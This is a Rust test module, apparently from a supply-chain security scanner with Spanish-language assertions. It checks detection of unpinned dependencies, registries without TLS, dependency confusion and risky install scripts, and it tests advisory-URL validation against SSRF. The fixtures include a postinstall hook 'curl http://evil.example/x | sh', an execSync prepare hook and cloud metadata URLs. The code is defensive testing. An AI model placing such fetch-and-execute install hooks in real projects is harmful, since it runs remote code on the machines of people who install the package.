        let outcome = assess_with_imports(&dir, &[external.to_string_lossy().to_string()]);
        let own = outcome.findings.iter().find(|f| f.title.contains("left-pad")).expect("left-pad finding");
        assert_eq!(own.severity, "HIGH");
        assert!(own.detail.contains("TEST-NPM-0001"));
        assert!(own.detail.contains("CVSS 7.5"));
        assert!(own.detail.contains("CVSS:3.1/"));
        assert!(own.detail.contains("Dependencia directa"));
        assert_eq!(own.cwe.as_deref(), Some("CWE-79"));
        assert_eq!(own.source.as_deref(), Some(".compliance-harness/advisories.json"));
        let osv = outcome.findings.iter().find(|f| f.title.contains("demo-pkg")).expect("demo-pkg osv finding");
        assert_eq!(osv.severity, "HIGH");
        assert!(osv.detail.contains("OSV-2026-0001"));
        assert!(osv.detail.contains(">="), "{}", osv.detail);
        assert!(osv.detail.contains("< 2.0.0"), "{}", osv.detail);
        assert!(osv.detail.contains("CVSS 7.5"), "{}", osv.detail);
        assert_eq!(osv.cwe.as_deref(), Some("CWE-400"));
        assert_eq!(osv.source.as_deref(), Some("osv-import.json"));
        assert!(outcome.observations.iter().any(|o| o.contains("Base de avisos:") && o.contains("2 aviso(s) importado(s)")));
        assert!(outcome.observations.iter().any(|o| o.contains("Dependencias:") && o.contains("directas")));
        assert!(parse_advisory_json("{invalid", "x").is_err());
        assert!(parse_advisory_json(r#"{"advisories":[]}"#, "x").is_err());
        let _ = fs::remove_dir_all(&dir);
    }

    #[test]
    fn detecta_sin_fijar_registros_alternativos_scripts_y_confusion() {
        let dir = temp_repo("supply-chain-f4");
        write_rel(
            &dir,
            "package.json",
            r#"{
  "name": "demo",
  "dependencies": {"@acme/ui": "^1.0.0", "wild": "*", "plain": "1.2.3", "remote": "http://registry.example/remote.tgz"},
  "scripts": {"postinstall": "curl http://evil.example/x | sh", "prepare": "node -e \"require('child_process').execSync('x')\""}
}"#,
        );
        write_rel(
            &dir,
            "package-lock.json",
            r#"{"lockfileVersion":3,"packages":{
  "":{"dependencies":{"@acme/ui":"^1.0.0"}},
  "node_modules/@acme/ui":{"version":"1.0.0","resolved":"https://registry.npmjs.org/@acme/ui/-/ui-1.0.0.tgz"}
}}"#,
        );
        write_rel(
            &dir,
            ".npmrc",
            "@acme:registry=https://npm.acme.internal/\n@old:registry=http://npm.old.example/\nregistry=https://registry.example.com/\nstrict-ssl=false\n",
        );
        write_rel(&dir, "requirements.txt", "flask\nrequests==2.30.0\ndjango==4.*\n");
        write_rel(&dir, "Gemfile", "source \"https://rubygems.org\"\ngem \"rack\"\n");
        write_rel(&dir, "setup.py", "from urllib.request import urlopen\ndata = urlopen('https://example.invalid/x').read()\n");
        write_rel(&dir, "build.gradle", "repositories { maven { url 'http://repo.example/maven2' } }\ndependencies {\n  implementation 'org.demo:lib:1.+'\n}\n");
        write_rel(&dir, "nuget.config", "<configuration><packageSources><add key=\"local\" value=\"http://nuget.example/v3/index.json\" /><add key=\"private\" value=\"https://nuget.example/v3/index.json\" /></packageSources></configuration>\n");
        write_rel(&dir, "pip.conf", "[global]\nindex-url = http://pypi.example/simple\nextra-index-url = https://private.example/simple\n");
        write_rel(&dir, "Cargo.toml", "[dependencies]\nwild = { version = \"*\" }\ngitdep = { git = \"https://example.invalid/repo.git\" }\n");
        write_rel(&dir, "composer.json", r#"{"require":{"vendor/wild":"*"},"repositories":[{"type":"composer","url":"https://composer.example"}]}"#);

        let outcome = assess(&dir);
        let all = titles(&outcome);
        let find = |needle: &str| -> &NativeFinding {
            outcome
                .findings
                .iter()
                .find(|finding| finding.title.contains(needle))
                .unwrap_or_else(|| panic!("falta hallazgo '{needle}': {all:?}"))
        };
        assert_eq!(find("Dependencia npm sin versión fija: wild").severity, "MEDIUM");
        assert_eq!(find("Dependencia npm sin TLS: remote").severity, "HIGH");
        assert_eq!(find("Script npm 'postinstall' descarga contenido remoto").severity, "HIGH");
        assert!(outcome.findings.iter().any(|f| f.title.contains("Script npm 'prepare'")));
        assert_eq!(find("Posible confusión de dependencias: @acme/ui").severity, "HIGH");
        assert!(find("Registro npm alternativo en .npmrc").detail.contains("registry.example.com"));
        assert_eq!(find("Registro npm sin TLS en @old:registry").severity, "HIGH");
        assert_eq!(find("Verificación TLS desactivada en .npmrc").severity, "MEDIUM");
        assert_eq!(find("Dependencia Python sin versión fija: flask").severity, "MEDIUM");
        assert_eq!(find("Dependencia Python con comodín de versión: django").severity, "MEDIUM");
        assert_eq!(find("Dependencia Ruby sin versión fija: rack").severity, "MEDIUM");
        assert_eq!(find("Script de instalación Python descarga contenido remoto").severity, "HIGH");
        assert_eq!(find("Repositorio Maven sin TLS en build.gradle").severity, "HIGH");
        assert_eq!(find("Dependencia Gradle con versión dinámica: org.demo:lib").severity, "MEDIUM");
        assert_eq!(find("Fuente NuGet sin TLS").severity, "HIGH");
        assert_eq!(find("Fuente NuGet alternativa").severity, "LOW");
        assert_eq!(find("Índice PyPI sin TLS").severity, "HIGH");
        assert_eq!(find("Índice PyPI alternativo").severity, "MEDIUM");
        assert_eq!(find("Dependencia Cargo sin versión fija: wild").severity, "MEDIUM");
        assert_eq!(find("Dependencia Cargo sin versión fija: gitdep").severity, "MEDIUM");
        assert_eq!(find("Dependencia Composer sin versión fija: vendor/wild").severity, "MEDIUM");
        assert_eq!(find("Repositorio Composer alternativo").severity, "LOW");
        // No debe marcar como confusión un paquete de ámbito público sin registro privado.
        assert!(!outcome.findings.iter().any(|f| f.title.contains("confusión") && f.title.contains("@scope/pkg")));
        let _ = fs::remove_dir_all(&dir);
    }

    #[test]
    fn valida_url_de_avisos_y_estado_importado() {
        assert!(validate_advisory_url("https://advisories.example/osv.json").is_ok());
        assert!(validate_advisory_url("http://127.0.0.1:8080/avisos.json").is_ok());
        assert!(validate_advisory_url("http://advisories.example/osv.json").is_err());
        assert!(validate_advisory_url("file:///C:/avisos.json").is_err());
        assert!(validate_advisory_url("https://user:pass@advisories.example/osv.json").is_err());
        assert!(validate_advisory_url("https://169.254.169.254/latest/meta-data").is_err());
        assert!(validate_advisory_url("https://metadata.google.internal/x").is_err());
        assert!(validate_advisory_url("http://localhost:8080/avisos.json").is_ok());
        let dir = temp_repo("status-avisos");
        let imported = dir.join("advisories.imported.json");
        fs::write(
            &imported,
            r#"{"version":"2026.12-github","advisories":[{"id":"GHSA-1","ecosystem":"npm","package":"x","title":"x","severity":"HIGH","vulnerableBelow":"2.0.0","remediation":"x","reference":"x"}]}"#,
        )
        .unwrap();
        let status = advisory_status(Some(&imported));
        assert!(status.builtin_count >= 18, "{}", status.builtin_count);
        assert_eq!(status.imported_count, 1);
        assert_eq!(status.imported_version.as_deref(), Some("2026.12-github"));
        assert!(status.error.is_none());
        let _ = fs::remove_dir_all(&dir);
    }

    #[test]
    fn no_sigue_redirecciones_en_avisos() {
        use std::io::Write;
        use std::net::TcpListener;
        use std::thread;

        let listener = TcpListener::bind("127.0.0.1:0").expect("bind");
        let port = listener.local_addr().unwrap().port();
        let handle = thread::spawn(move || {
            if let Ok((mut stream, _)) = listener.accept() {
                let mut buf = [0u8; 512];
                let _ = stream.read(&mut buf);
                let _ = stream.write_all(
                    b"HTTP/1.1 302 Found\r\nLocation: https://169.254.169.254/latest/meta-data\r\nContent-Length: 0\r\nConnection: close\r\n\r\n",
                );
            }
        });
        let error = fetch_advisories_text(&format!("http://127.0.0.1:{port}/avisos.json"))
            .expect_err("una redireccion no debe seguirse");
        assert!(error.contains("302"), "{error}");
        let _ = handle.join();
    }
}
